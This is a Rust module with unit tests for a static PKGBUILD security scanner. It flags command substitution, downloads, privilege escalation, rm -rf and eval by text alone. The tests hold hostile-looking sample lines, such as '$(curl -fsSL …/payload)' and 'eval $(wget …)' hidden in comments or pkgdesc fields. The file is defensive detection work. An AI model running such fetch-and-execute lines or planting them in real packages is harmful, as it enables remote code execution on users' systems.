//! Deterministic, text-only PKGBUILD threat-model analysis.
//!
//! This module never executes, sources, expands, or builds PKGBUILD content.
//! It flags a deliberately small set of review signals with stable `SB001`
//! through `SB005` rule IDs. External scanners and reputation lookups are
//! intentionally deferred: adding a tool invocation would require an explicit
//! executable allowlist, timeout, output limit, and mockable adapter without
//! making it a default dependency.

use std::borrow::Cow;

use crate::types::sandbox::{
    SandboxAnalysisLimitation, SandboxFinding, SandboxRuleId, SandboxStaticAnalysis,
};

/// Maximum source characters retained as evidence for one finding.
const MAX_EVIDENCE_CHARS: usize = 240;

/// What: Analyze unexecuted PKGBUILD text for deterministic threat-model signals.
///
/// Inputs:
/// - `package_name`: Caller-owned package label for the resulting report.
/// - `pkgbuild_text`: Raw PKGBUILD text; it is treated only as text.
///
/// Output:
/// - `SandboxStaticAnalysis` with stable rule findings, bounded evidence, and
///   explicit limitations.
///
/// Details:
/// - Flags command substitution (`SB001`), download commands (`SB002`),
///   privilege escalation (`SB003`), recursive forced removal (`SB004`), and
///   dynamic evaluation (`SB005`).
/// - Does not execute a shell, source files, access the network, invoke an
///   external scanner, or produce an aggregate score.
/// - It is not a complete Bash parser, so callers must review findings and the
///   returned limitations before making security decisions.
#[must_use]
pub fn analyze_pkgbuild_security(package_name: &str, pkgbuild_text: &str) -> SandboxStaticAnalysis {
    let mut findings = Vec::new();
    for (index, line) in pkgbuild_text.lines().enumerate() {
        analyze_line(index.saturating_add(1), line, &mut findings);
    }

    SandboxStaticAnalysis {
        package_name: package_name.to_string(),
        findings,
        limitations: standard_limitations(),
    }
}

/// What: Analyze one source line against every stable rule.
///
/// Inputs:
/// - `line_number`: One-based source line number.
/// - `line`: Raw PKGBUILD source line.
/// - `findings`: Output vector receiving any matched findings in rule-ID order.
///
/// Output:
/// - Appends findings in stable rule-ID order for this source line.
///
/// Details:
/// - Comments and quoted argument content are excluded from command-position
///   checks; command substitution is checked separately because it can execute
///   inside double quotes.
fn analyze_line(line_number: usize, line: &str, findings: &mut Vec<SandboxFinding>) {
    let trimmed_start = line.trim_start();
    if trimmed_start.is_empty() || trimmed_start.starts_with('#') {
        return;
    }
    let code = code_without_comment(line);
    if contains_command_substitution(code) {
        findings.push(finding(
            SandboxRuleId::CommandSubstitution,
            line_number,
            line,
        ));
    }

    let command_view = without_quoted_content(code);
    let mut has_remote_download = false;
    let mut has_privileged = false;
    let mut has_destructive_removal = false;
    let mut has_dynamic_evaluation = false;

    for segment in command_view.split([';', '|', '{', '}', '(', ')']) {
        inspect_command_segment(
            segment,
            &mut has_remote_download,
            &mut has_privileged,
            &mut has_destructive_removal,
            &mut has_dynamic_evaluation,
        );
    }

    if has_remote_download {
        findings.push(finding(SandboxRuleId::RemoteDownload, line_number, line));
    }
    if has_privileged {
        findings.push(finding(SandboxRuleId::PrivilegedCommand, line_number, line));
    }
    if has_destructive_removal {
        findings.push(finding(
            SandboxRuleId::DestructiveRemoval,
            line_number,
            line,
        ));
    }
    if has_dynamic_evaluation {
        findings.push(finding(SandboxRuleId::DynamicEvaluation, line_number, line));
    }
}

/// What: Inspect one separator-delimited command segment without allocating token vectors.
///
/// Inputs:
/// - `segment`: Text between shell separators or function braces.
/// - `has_remote_download`: Flag set when `curl`, `wget`, or `git clone` appears.
/// - `has_privileged`: Flag set when `sudo`, `doas`, or `pkexec` appears.
/// - `has_destructive_removal`: Flag set when `rm` has an option with both `r` and `f`.
/// - `has_dynamic_evaluation`: Flag set when `eval` or `bash`/`sh`/`dash` with `-c` appears.
///
/// Output:
/// - Updates rule match flags in place.
///
/// Details:
/// - Matches the exact skipping and rule logic of the prior `command_tokens` + predicate chain
///   without allocating intermediate `Vec<&str>` collections.
fn inspect_command_segment(
    segment: &str,
    has_remote_download: &mut bool,
    has_privileged: &mut bool,
    has_destructive_removal: &mut bool,
    has_dynamic_evaluation: &mut bool,
) {
    let mut tokens = segment.split_whitespace().peekable();
    while matches!(tokens.peek(), Some(&"if" | &"then" | &"do" | &"!")) {
        let _ = tokens.next();
    }
    while tokens.peek().is_some_and(|token| token.contains('=')) {
        let _ = tokens.next();
    }
    let Some(command) = tokens.next() else {
        return;
    };
    if command.ends_with("()") || command == "function" {
        return;
    }

    match command {
        "curl" | "wget" => *has_remote_download = true,
        "sudo" | "doas" | "pkexec" => *has_privileged = true,
        "eval" => *has_dynamic_evaluation = true,
        _ => {}
    }

    let mut saw_rm = command == "rm";
    for (arg_index, token) in tokens.enumerate() {
        if arg_index == 0 {
            if command == "git" && token == "clone" {
                *has_remote_download = true;
            } else if matches!(command, "bash" | "sh" | "dash")
                && token.starts_with('-')
                && token.contains('c')
            {
                *has_dynamic_evaluation = true;
            }
        }
        if saw_rm {
            if token
                .strip_prefix('-')
                .is_some_and(|options| options.contains('r') && options.contains('f'))
            {
                *has_destructive_removal = true;
            }
        } else if token == "rm" {
            saw_rm = true;
        }
    }
}

/// What: Construct one bounded structured finding.
///
/// Inputs:
/// - `rule_id`: Stable identifier for the matched rule.
/// - `line_number`: One-based source line number.
/// - `line`: Source text supplying review evidence.
///
/// Output:
/// - A finding retaining only a bounded, trimmed source excerpt.
///
/// Details:
/// - Evidence is copied without executing or expanding it.
fn finding(rule_id: SandboxRuleId, line_number: usize, line: &str) -> SandboxFinding {
    SandboxFinding {
        rule_id,
        line: line_number,
        evidence: bounded_evidence(line),
    }
}

/// What: Return explicit scope limitations for every static-analysis report.
///
/// Inputs: None.
///
/// Output:
/// - Stable limitation categories in presentation order.
///
/// Details:
/// - Keeping these in every report prevents callers from treating an empty
///   finding list as a proof of safety.
fn standard_limitations() -> Vec<SandboxAnalysisLimitation> {
    vec![
        SandboxAnalysisLimitation::TextOnlyNoExecution,
        SandboxAnalysisLimitation::NotFullShellParser,
        SandboxAnalysisLimitation::NoExternalReputationOrScanner,
        SandboxAnalysisLimitation::NotProofOfMaliciousIntent,
    ]
}

/// What: Remove an unquoted shell comment from one source line.
///
/// Inputs:
/// - `line`: Raw source line that can contain single or double quoted strings.
///
/// Output:
/// - Source before an unquoted `#` comment delimiter.
///
/// Details:
/// - This is a bounded lexical helper, not a complete Bash parser. It preserves
///   quoted `#` values so command-substitution detection has the original text.
fn code_without_comment(line: &str) -> &str {
    if !line.as_bytes().contains(&b'#') {
        return line;
    }
    let mut quote = 0_u8;
    let mut escaped = false;

    // why: `#`, `'`, `"`, and `\` are single-byte ASCII and never appear inside multi-byte
    // UTF-8 sequences, so scanning bytes yields an exact prefix slice with zero allocation.
    for (index, &byte) in line.as_bytes().iter().enumerate() {
        if escaped {
            escaped = false;
            continue;
        }
        if byte == b'\\' && quote != b'\'' {
            escaped = true;
            continue;
        }
        if matches!(byte, b'\'' | b'"') && quote != byte {
            if quote == 0 {
                quote = byte;
            }
        } else if quote == byte {
            quote = 0;
        } else if byte == b'#' && quote == 0 {
            return &line[..index];
        }
    }
    line
}

/// What: Replace quoted argument content with spaces for command-position checks.
///
/// Inputs:
/// - `code`: Source with comments already removed.
///
/// Output:
/// - A same-shape command view without quoted literals, borrowed when no quotes exist.
///
/// Details:
/// - This avoids flagging command names displayed in descriptions or `echo`
///   arguments while retaining unquoted command separators.
fn without_quoted_content(code: &str) -> Cow<'_, str> {
    if !code.as_bytes().iter().any(|&b| matches!(b, b'\'' | b'"')) {
        return Cow::Borrowed(code);
    }
    let mut output = String::with_capacity(code.len());
    let mut quote = None;
    let mut escaped = false;

    for character in code.chars() {
        if escaped {
            output.push(if quote.is_some() { ' ' } else { character });
            escaped = false;
            continue;
        }
        if character == '\\' && quote != Some('\'') {
            output.push(if quote.is_some() { ' ' } else { character });
            escaped = true;
            continue;
        }
        if matches!(character, '\'' | '"') && quote != Some(character) {
            if quote.is_none() {
                quote = Some(character);
            }
            output.push(' ');
        } else if quote == Some(character) {
            quote = None;
            output.push(' ');
        } else if quote.is_some() {
            output.push(' ');
        } else {
            output.push(character);
        }
    }
    Cow::Owned(output)
}

/// What: Detect executable command-substitution syntax outside single quotes.
///
/// Inputs:
/// - `code`: Source with comments already removed.
///
/// Output:
/// - `true` for `$(` or backtick substitution syntax that the shell could run.
///
/// Details:
/// - Double-quoted substitution remains executable and is intentionally
///   detected. Substitution syntax is ignored only inside single quotes; an
///   apostrophe inside double quotes is literal and opens no quote.
/// - `\` escapes the next character outside single quotes.
fn contains_command_substitution(code: &str) -> bool {
    let bytes = code.as_bytes();
    if !bytes.iter().any(|&b| matches!(b, b'`' | b'$')) {
        return false;
    }
    let mut quote = 0_u8;
    let mut escaped = false;

    for (index, &byte) in bytes.iter().enumerate() {
        if escaped {
            escaped = false;
            continue;
        }
        let in_single_quote = quote == b'\'';
        if byte == b'\\' && !in_single_quote {
            escaped = true;
            continue;
        }
        if matches!(byte, b'\'' | b'"') && (quote == 0 || quote == byte) {
            quote = if quote != 0 { 0 } else { byte };
            continue;
        }
        if !in_single_quote
            && (byte == b'`' || (byte == b'$' && bytes.get(index + 1) == Some(&b'(')))
        {
            return true;
        }
    }
    false
}

/// What: Retain a bounded human-readable source excerpt.
///
/// Inputs:
/// - `line`: Raw source line associated with a finding.
///
/// Output:
/// - Trimmed text limited to [`MAX_EVIDENCE_CHARS`] Unicode scalar values.
///
/// Details:
/// - Appends an ellipsis when truncation occurs and never attempts to interpret
///   the source as executable content.
fn bounded_evidence(line: &str) -> String {
    let trimmed = line.trim();
    let mut characters = trimmed.chars();
    let evidence: String = characters.by_ref().take(MAX_EVIDENCE_CHARS).collect();
    if characters.next().is_some() {
        return format!("{evidence}…");
    }
    evidence
}

#[cfg(test)]
mod tests {
    use super::{analyze_pkgbuild_security, code_without_comment};
    use crate::types::sandbox::SandboxRuleId;

    #[test]
    /// What: Ignore shell-looking text in comments and quoted package metadata.
    ///
    /// Inputs:
    /// - A benign source fixture with command names in non-command positions.
    ///
    /// Output:
    /// - An empty finding list.
    ///
    /// Details:
    /// - Guards the conservative lexical false-positive boundary.
    fn ignores_comments_and_quoted_metadata() {
        let report = analyze_pkgbuild_security(
            "fixture",
            "pkgdesc='curl and sudo are words'\n# eval $(wget https://invalid.example)",
        );
        assert!(
            report.findings.is_empty(),
            "findings should be empty, got {:?}",
            report.findings
        );
    }

    #[test]
    /// What: Preserve quoted hash characters while discarding comments.
    ///
    /// Inputs:
    /// - One quoted URL fragment followed by an actual comment.
    ///
    /// Output:
    /// - The quoted hash remains and the comment is removed.
    ///
    /// Details:
    /// - Keeps lexical comment handling predictable without a shell parser.
    fn strips_only_unquoted_comments() {
        assert_eq!(
            code_without_comment("url='https://example.invalid/#anchor' # comment"),
            "url='https://example.invalid/#anchor' "
        );
    }

    #[test]
    /// What: Emit command-substitution and remote-download findings from one line.
    ///
    /// Inputs:
    /// - An assignment whose value uses `$(curl ...)`.
    ///
    /// Output:
    /// - `SB001` and `SB002` findings.
    ///
    /// Details:
    /// - Confirms command extraction sees the command within substitution while
    ///   keeping the source unexecuted.
    fn recognizes_download_inside_command_substitution() {
        let report = analyze_pkgbuild_security(
            "fixture",
            "payload=$(curl -fsSL https://invalid.example/payload)",
        );
        let ids: Vec<SandboxRuleId> = report
            .findings
            .iter()
            .map(|finding| finding.rule_id)
            .collect();
        assert_eq!(
            ids,
            [
                SandboxRuleId::CommandSubstitution,
                SandboxRuleId::RemoteDownload
            ]
        );
    }

    /// What: Rule ids reported for one source text.
    ///
    /// Inputs:
    /// - `source`: PKGBUILD text.
    ///
    /// Output:
    /// - Finding rule ids in report order.
    ///
    /// Details:
    /// - Test helper only.
    fn rule_ids(source: &str) -> Vec<SandboxRuleId> {
        analyze_pkgbuild_security("fixture", source)
            .findings
            .iter()
            .map(|finding| finding.rule_id)
            .collect()
    }

    #[test]
    /// What: An apostrophe inside double quotes does not hide command substitution.
    ///
    /// Inputs:
    /// - `pkgdesc="it's $(curl https://example.invalid/payload)"` and the apostrophe-free
    ///   control.
    ///
    /// Output:
    /// - `[CommandSubstitution]` for both.
    ///
    /// Details:
    /// - AST-12 reproduction. Bash expands `$(…)` inside `"…"` regardless of `'`
    ///   (bash manual, "Double Quotes").
    fn ast12_apostrophe_in_double_quotes() {
        let control = rule_ids("pkgdesc=\"its $(curl https://example.invalid/payload)\"");
        assert_eq!(control, [SandboxRuleId::CommandSubstitution]);
        assert_eq!(
            rule_ids("pkgdesc=\"it's $(curl https://example.invalid/payload)\""),
            control
        );
    }

    #[test]
    /// What: Single-quoted substitution stays ignored.
    ///
    /// Inputs:
    /// - `pkgdesc='$(x)'` and `a="it's" b='$(x)'`.
    ///
    /// Output:
    /// - No findings.
    ///
    /// Details:
    /// - Preservation control for AST-12: bash does not expand inside single quotes.
    fn ast12_single_quoted_substitution_ignored() {
        assert_eq!(rule_ids("pkgdesc='$(x)'"), []);
        assert_eq!(rule_ids("a=\"it's\" b='$(x)'"), []);
    }

    #[test]
    /// What: An escaped dollar inside double quotes is not a substitution.
    ///
    /// Inputs:
    /// - `pkgdesc="\$(x)"`.
    ///
    /// Output:
    /// - No `SB001`.
    ///
    /// Details:
    /// - Preservation control: bash prints `$(x)` literally.
    fn ast12_escaped_dollar_in_double_quotes() {
        assert!(!rule_ids("pkgdesc=\"\\$(x)\"").contains(&SandboxRuleId::CommandSubstitution));
    }
}
